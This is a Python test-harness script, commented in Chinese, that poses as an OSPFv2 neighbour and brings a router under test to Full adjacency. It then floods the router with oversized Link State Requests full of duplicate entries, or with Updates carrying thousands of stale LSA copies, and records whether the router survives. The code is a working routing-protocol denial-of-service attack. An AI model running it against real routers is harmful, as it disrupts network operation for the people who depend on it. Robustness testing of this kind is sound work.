#!/usr/bin/env python3
"""冒充一个 OSPFv2 点对点邻居,和被测走到 Full,再发塞满请求或旧版本的报文(OSPF-020)。

  ospf_flood.py 模式 --iface e0 --src 192.0.2.2 --dst 192.0.2.1 [选项]    在对端的命名空间里、以 root 跑;那头不要再跑别的 OSPF

模式:
  repeat     先放进一条约 64 KB 的 LSA,再发 --count 个请求,每个塞满对它的重复请求(五千多条)
  old        同上,但发的是更新,每个塞满它的旧版本(两千七百条,每条 24 字节)
  distinct   先放进 --lsas 条约 64 KB、各不相同的 LSA 把库灌大,再发 --count 个请求,每个把它们全要一遍

怎么走到能发请求的状态:hello 里列出被测 → 我们的路由器号更大,当主,交换数据库描述(我们报空库)→ 被测没有要向我们要的,
直接到 Full。所以 --rid 必须大于被测的。区域 0,不认证,hello、dead 要与被测配置一致;被测的接口要写 type ptp。

--count 0 只灌库不攻击,配 --hold 维持邻居用。

标准输出一行一个 JSON:
  {"at": "full" | "loaded" | "attack" | "done", "t": 单调时刻, …}
  done 里有:收到的更新报文个数与字节数、--hold 秒里被测是否还在发 hello 并且还认我们
退出码:0 走完;3 没走到能攻击的状态(作废,不是被测的错)
"""
import argparse
import fcntl
import json
import os
import select
import socket
import struct
import sys
import time

p = argparse.ArgumentParser()
p.add_argument("mode", choices=["repeat", "old", "distinct"])
p.add_argument("--iface", required=True)
p.add_argument("--src", required=True)
p.add_argument("--dst", required=True)
p.add_argument("--rid", default="203.0.113.250")
p.add_argument("--hello", type=int, default=10)
p.add_argument("--dead", type=int, default=40)
p.add_argument("--count", type=int, default=32)
p.add_argument("--lsas", type=int, default=300)
p.add_argument("--go", help="放好 LSA 之后先等这个文件出现再攻击,等的时候照常维持邻居")
p.add_argument("--hold", type=float, default=30, help="攻击之后再维持多少秒")
A = p.parse_args()

ALL = "224.0.0.5"
ME = socket.inet_aton(A.rid)
FAR = 0xCB007200  # 编出来的路由器号从 203.0.114.0 起
SN = 0x80000064
I, M, MS = 4, 2, 1

s = socket.socket(socket.AF_INET, socket.SOCK_RAW, 89)
s.setsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE, A.iface.encode())
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 8 << 20)
s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 << 20)
s.setsockopt(socket.IPPROTO_IP, 10, 0)  # IP_MTU_DISCOVER = DONT:64 KB 的报文要分片
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 1)
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_LOOP, 0)
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(A.src))
s.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, socket.inet_aton(ALL) + socket.inet_aton(A.src))
# 不绑地址:绑了单播地址,内核就不把发往组播地址的 hello 交给它。源地址由路由和 IP_MULTICAST_IF 定
MTU = struct.unpack("16sI", fcntl.ioctl(s, 0x8921, struct.pack("16s16x", A.iface.encode()))[:20])[1]


def say(at, **kw):
    print(json.dumps({"at": at, "t": time.monotonic(), **kw}, ensure_ascii=False), flush=True)


def ipsum(b):
    x = sum(struct.unpack(f"!{len(b) // 2}H", b))
    while x >> 16:
        x = (x & 0xFFFF) + (x >> 16)
    return ~x & 0xFFFF


def packet(ty, body):
    n = 24 + len(body)
    assert n % 4 == 0 and n <= 65515, n
    h = struct.pack("!BBH4s4sHH", 2, ty, n, ME, bytes(4), 0, 0)
    return struct.pack("!BBH4s4sHH", 2, ty, n, ME, bytes(4), ipsum(h + body), 0) + bytes(8) + body


def send(ty, body, dst=None):
    s.sendto(packet(ty, body), (dst or A.dst, 0))


def lsa(rt, sn, size):
    """编出来的路由器 rt 的 Router-LSA,正文约 size 字节,全是末梢网段。"""
    n = (size - 4) // 12
    body = struct.pack("!I", n) + b"".join(struct.pack("!IIBBH", 0xC6330000 + k, 0xFFFFFFFF, 3, 0, 1) for k in range(n))
    b = bytearray(struct.pack("!HBBIIIHH", 1, 2, 1, rt, rt, sn, 0, 20 + len(body)) + body)
    c0 = c1 = 0
    for x in b[2:]:
        c0 = (c0 + x) % 255
        c1 = (c1 + c0) % 255
    # 校验和在第 16 字节,算的时候从第 2 字节起
    x = ((len(b) - 16 - 1) * c0 - c1) % 255 or 255
    y = 510 - c0 - x
    b[16], b[17] = x, y - 255 if y > 255 else y
    return bytes(b)


peer = {"rid": None, "sees_us": 0.0, "hello": 0.0}
got = {"packets": 0, "bytes": 0, "acks": set()}
dd = {"seq": 0x1000, "flags": I | M | MS, "at": 0.0, "done": False}
next_hello = 0.0


def turn(wait=0.05):
    """收一轮,到点的发掉。"""
    global next_hello
    now = time.monotonic()
    if now >= next_hello:
        next_hello = now + A.hello
        send(1, struct.pack("!IHBBIII", 0xFFFFFFFC, A.hello, 2, 1, A.dead, 0, 0) + (peer["rid"] or b""), ALL)
    if peer["sees_us"] and not dd["done"] and now - dd["at"] > 1:
        dd["at"] = now
        send(2, struct.pack("!HBBI", MTU, 2, dd["flags"], dd["seq"]))
    while select.select([s], [], [], wait)[0]:
        wait = 0
        b, (src, _) = s.recvfrom(65536)
        if src != A.dst:
            continue
        o = b[(b[0] & 15) * 4:]
        if len(o) < 24 or o[0] != 2:
            continue
        o = o[:struct.unpack("!H", o[2:4])[0]]
        if o[1] == 1:
            first = peer["rid"] is None
            peer["rid"], peer["hello"] = o[4:8], time.monotonic()
            if ME in [o[k:k + 4] for k in range(44, len(o), 4)]:
                peer["sees_us"] = time.monotonic()
            if first:
                if ME <= o[4:8]:
                    sys.exit("--rid 要大于被测的路由器号")
                next_hello = 0
        elif o[1] == 2 and not dd["done"]:
            flags, seq = o[27], struct.unpack("!I", o[28:32])[0]
            if flags & MS or seq != dd["seq"]:
                continue
            if not dd["flags"] & I and not flags & M:
                dd["done"] = True
                continue
            dd.update(seq=dd["seq"] + 1, flags=MS, at=0.0)
        elif o[1] == 4:
            got["packets"] += 1
            got["bytes"] += len(o)
            at, heads = 28, []
            while at + 20 <= len(o):
                heads.append(o[at:at + 20])
                at += max(struct.unpack("!H", o[at + 18:at + 20])[0], 20)
            for k in range(0, len(heads), 60):
                send(5, b"".join(heads[k:k + 60]), ALL)
        elif o[1] == 5:
            got["acks"].update(struct.unpack("!I", o[k + 8:k + 12])[0] for k in range(24, len(o) - 19, 20))


def until(what, f, limit):
    end = time.monotonic() + limit
    while not f():
        if time.monotonic() > end:
            say("void", why=f"等不到:{what}", peer={k: v if not isinstance(v, bytes) else socket.inet_ntoa(v) for k, v in peer.items()})
            sys.exit(3)
        turn()


until("交换完数据库描述", lambda: dd["done"], 4 * A.dead)
say("full", peer=socket.inet_ntoa(peer["rid"]))

many = A.lsas if A.mode == "distinct" else 1
rts = [FAR + k for k in range(many)]
for rt in rts:
    big = lsa(rt, SN, 65400)
    for _ in range(5):
        # 第二份完全相同:被测立即确认,不用等 2.5 秒一次的延迟确认
        send(4, struct.pack("!I", 1) + big)
        send(4, struct.pack("!I", 1) + big)
        end = time.monotonic() + 3
        while rt not in got["acks"] and time.monotonic() < end:
            turn()
        if rt in got["acks"]:
            break
    else:
        say("void", why="被测没有确认放进去的 LSA")
        sys.exit(3)
say("loaded", lsas=many)

if A.mode == "old":
    attack = packet(4, struct.pack("!I", 2700) + lsa(rts[0], SN - 1, 4) * 2700)
else:
    one = [struct.pack("!III", 1, rt, rt) for rt in rts]
    attack = packet(3, b"".join((one * (5400 // len(one) + 1))[:5400]))
while A.go and not os.path.exists(A.go):
    turn(0.01)
turn(0)
got.update(packets=0, bytes=0)
t0 = time.monotonic()
for _ in range(A.count):
    s.sendto(attack, (A.dst, 0))
say("attack", count=A.count, size=len(attack), took=round(time.monotonic() - t0, 3))
end = time.monotonic() + A.hold
while time.monotonic() < end:
    turn()
now = time.monotonic()
say("done", packets=got["packets"], bytes=got["bytes"], hello_ago=round(now - peer["hello"], 1), still_sees_us=now - peer["sees_us"] < 2 * A.hello + 1)
